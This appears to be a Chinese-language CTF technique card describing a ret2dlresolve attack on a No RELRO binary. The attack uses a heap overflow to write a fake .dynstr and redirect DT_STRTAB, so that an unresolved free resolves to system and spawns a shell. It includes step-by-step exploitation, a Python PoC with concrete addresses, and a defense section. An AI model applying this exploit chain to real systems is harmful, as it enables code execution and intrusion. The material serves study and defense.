---
id: binary-pwn-stack-ret2dlresolve-heap-arbitrary-write-dystrtab
title: No RELRO ret2dlresolve 堆路线：堆溢出任意地址写改 .dynstr 与 .dynamic，free 解析为 system 无栈溢出 getshell
type: scenario
domain: binary
path: binary/pwn/stack
technique: ret2dlresolve
aliases:
- ret2dlresolve 堆利用
- 堆任意写改 DT_STRTAB
- free 改 system
- 伪造 .dynstr
- 无栈溢出 ret2dlresolve
tags:
- pwn
- heap
- ret2dlresolve
- no-relro
- dynstr
- dynamic
- plt
- got
- elf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V749
  verified_at: '2026-11-14T11:59:37+08:00'
  notes: 已对照原文与34张截图核对：堆菜单 add/edit/free 任意写、fake_dynstr 偏移（free@0x400457、.dynstr@0x4003F8、0x40045E 起补13个0至 GLIBC_2.4@0x40046B）、DT_STRTAB 条目 0x601EA8、改指针为0x6020E0、delete(3) 触发 free→system、cat flag 成功（flag{76e0873b-...}）均与截图一致。修正：原文示例为 64 位二进制，DT_STRTAB 条目应为 Elf64_Dyn、指针在条目 +8（原写 32 位 Elf32_Dyn +4 有误）；x64 变体改为 reloc_arg=1 对应 strlen 重定位项、伪 dynstr 使该符号名解析为 system。dedup：与 no-relro-dystrtab 卡核心同为 DT_STRTAB 劫持但本卡写原语为堆任意写、触发为 free 首次解析、无栈溢出，属不同复用场景，保留；另两条路线已按同链合并入既有 partial-relro-32 与 no-relro-dystrtab 卡。CTF 题目无组件版本，不设 affected_versions。
---

## 一句话结论

程序 No RELRO（`.dynamic` 可写）且存在堆溢出/任意地址写时，不需要栈溢出也能实施 ret2dlresolve：先把伪造的 `.dynstr` 写到 `.bss`（把其中 `free` 字符串原位替换为等长 `system`，保持其余字符串偏移不变），再用任意写把 `.dynamic` 中 `DT_STRTAB` 指针改为该伪造表地址，最后触发尚未解析过的 `free`，`_dl_fixup` 按伪造字符串表把 `free` 解析成 `system`，其参数 `/bin/sh` 即 getshell。

## 原理

- **ret2dlresolve 查表公式**：延迟绑定解析时 `_dl_fixup` 从 `link_map` 的 `.dynamic` 取 `DT_JMPREL`、`DT_SYMTAB`、`DT_STRTAB`，依次计算 `reloc = DT_JMPREL + reloc_arg`、`sym = DT_SYMTAB + (reloc->r_info>>8)*sizeof(Sym)`、函数名 = `DT_STRTAB + sym->st_name`。解析器完全信任 `.dynamic` 里的 `DT_STRTAB`，No RELRO 下该指针可被改写。
- **任意写原语来自堆**：示例程序为 add/edit/free 菜单：add 先 `calloc` 一个结构体存放数据指针与大小、再 `calloc` 数据块；edit 重新读入 size 后按新 size 写数据，造成堆溢出，可覆盖相邻结构体的数据指针，按 1 字节粒度把「结构体 2 的数据指针」改成任意地址，再 edit(2) 即任意地址写。
- **伪造 .dynstr 的偏移对齐**：字符串表按字节偏移引用，替换必须等长且后续版本字符串的偏移保持可用。原表 `free` 位于 0x400457（相对 .dynstr 基址 0x4003F8 的偏移 0x5F），从该位置写入 `system\0`（0x400457–0x40045D），再从 0x40045E 起补 13 个 0 覆盖原 `__gmon_start__` 区域，使 `GLIBC_2.4\0GLIBC_2.2.5\0` 仍从原偏移 0x40046B 开始；这样解析器按 `st_name` 取到的名字变为 `system`，后续版本字符串偏移也不变。
- **改 DT_STRTAB**：`.dynamic` 中 `DT_STRTAB` 条目（本例为 64 位 `Elf64_Dyn`，指针在条目 +8）原值指向真实 `.dynstr`（如 0x601EA8 为 `DT_STRTAB` 条目，条目 +8 即 0x601EA8+8 位置存指针的值）；把该指针值改为伪造表地址，之后所有解析都基于伪造字符串表。
- **触发解析**：`free` 从未被调用过（延迟绑定未解析）时，调用 `free("/bin/sh")` 会走 PLT → `_dl_runtime_resolve` → `_dl_fixup`，按伪造表查到的名字是 `system`，GOT 项被填为 `system` 并跳转，`/bin/sh` 作为参数执行。若目标函数已解析过，则不会再走解析器，需要换未解析函数或改用其它路线。
- 与栈上 ROP 路线的区别：整条链只需要一个任意地址写原语和一次「未解析函数」调用，不依赖可控返回地址/栈迁移；原文该路线在真实题目中实测 `cat flag` 成功。

## 触发条件

- 目标为 No RELRO（`.dynamic` 可写、延迟绑定开启），且非 PIE 或已知节区地址。
- 存在任意地址写原语（本例为堆溢出改结构体数据指针；其它堆漏洞/写原语亦可）。
- `.bss` 等可写段有足够空间放伪造字符串表；目标二进制中有等长可替换的导入函数名（如 `free`→`system`）。
- 被触发函数尚未被解析（未调用过），或能迫使重新解析。

## 利用步骤

1. 查看 `.dynstr` 布局，选定要替换的导入函数（如 `free`）与等长目标函数（`system`），计算替换后各后续字符串的偏移与所需补空字节位置。
2. 在 `.bss` 选定伪造字符串表地址，按真实 `.dynstr` 布局构造 `fake_dynstr`：原偏移前导空字节 + `system\0` + 补空 + 版本字符串等，保证 `st_name` 引用同样有效。
3. 用堆任意写先把「结构体 2 的数据指针」改成伪造表地址，`edit(2)` 写入 `fake_dynstr`。
4. 再把「结构体 2 的数据指针」改成 `.dynamic` 中 `DT_STRTAB` 指针字段地址，`edit(2, 4/8, p32/p64(fake_dynstr))` 覆盖该指针。
5. 触发未被解析过的函数（如 `free("/bin/sh")`），`_dl_fixup` 按伪造表解析出 `system` 并执行，得到 shell。
6. 原文实测：交互中执行 `cat flag` 成功读取 flag。

## PoC

```python
# 堆菜单场景关键步骤（地址取自原文示例，需按目标 ELF 重算）
fake_dynstr_address = 0x6020E0
free_offset = 0x400457 - 0x4003F8     # free 相对 .dynstr 起始的偏移
libc_offset = 0x40046B - 0x40045E     # 后续字符串的相对偏移
fake_dynstr  = b'\x00' * free_offset + b'system\x00'
fake_dynstr += b'\x00' * libc_offset
fake_dynstr += b'GLIBC_2.4\x00GLIBC_2.2.5\x00'

strtab = 0x601EA8 + 0x8               # .dynamic 中 DT_STRTAB 指针字段

# 1) 改结构体2的数据指针 -> fake_dynstr_address，写入伪造字符串表
payload = b'A' * 0x10 + p64(0) + p64(0x21) + p64(0) + p64(fake_dynstr_address)
edit(1, len(payload), payload)
edit(2, len(fake_dynstr), fake_dynstr)

# 2) 再改数据指针 -> DT_STRTAB 指针字段，覆盖为伪造表地址
payload = b'A' * 0x10 + p64(0) + p64(0x21) + p64(0) + p64(strtab)
edit(1, len(payload), payload)
edit(2, 0x8, p64(fake_dynstr_address))

# 3) 触发尚未解析的 free("/bin/sh")
delete(3)
```

原文在 64 位环境实测该链执行 `cat flag` 成功；堆原语细节（菜单读写需补齐字节数等）按各题实现调整。

## 变体与关联

- 同族：栈溢出 + ROP 改写 `DT_STRTAB` 的路线见 `[[binary-pwn-stack-ret2dlresolve-no-relro-dystrtab]]`；本卡区别在写原语来自堆溢出/任意地址写，无需栈溢出与栈迁移。
- 同族：32 位 Partial RELRO 伪造 reloc_arg/Elf32_Rel/Elf32_Sym 的路线见 `[[binary-pwn-stack-ret2dlresolve-partial-relro-32-fake-reloc]]`（本文 XDCTF2015 例题即该路线，合并入该卡）；x64 No RELRO 用 `plt_0 + reloc_arg=1`（1 为 strlen 在 `.rela.plt` 中的重定位项下标，伪造 dynstr 使该符号名解析为 `system`；原文用 pop rdi/rsi 直接布置 read 参数后调用 PLT0，把 1 放在返回地址后）则属 `[[binary-pwn-stack-ret2dlresolve-no-relro-dystrtab]]` 卡的 64 位变体。
- 变体：可用任意写直接伪造 `Elf32_Rel/Elf32_Sym`（Partial RELRO 时 `.dynamic` 只读）；`free→system` 等长替换也可换成其它等长函数名。
- 边界：Full RELRO/BIND_NOW、PIE+ASLR、目标函数已解析且无法重新触发时链不成立。

## 检测与防御

- 编译启用 Full RELRO + BIND_NOW，`.dynamic` 只读且关闭延迟绑定，该手法失效；启用 PIE + ASLR 隐藏节区地址。
- 运行期校验 `.dynamic` 中 `DT_STRTAB`、`DT_SYMTAB`、`DT_JMPREL` 是否仍指向合法节区，监控 `.bss` 中形似字符串表/重定位结构的数据。
- 堆层防护：安全分配器、边界检查、消除「先读 size 再写」造成的溢出；seccomp 限制 execve 降低 getshell 危害。
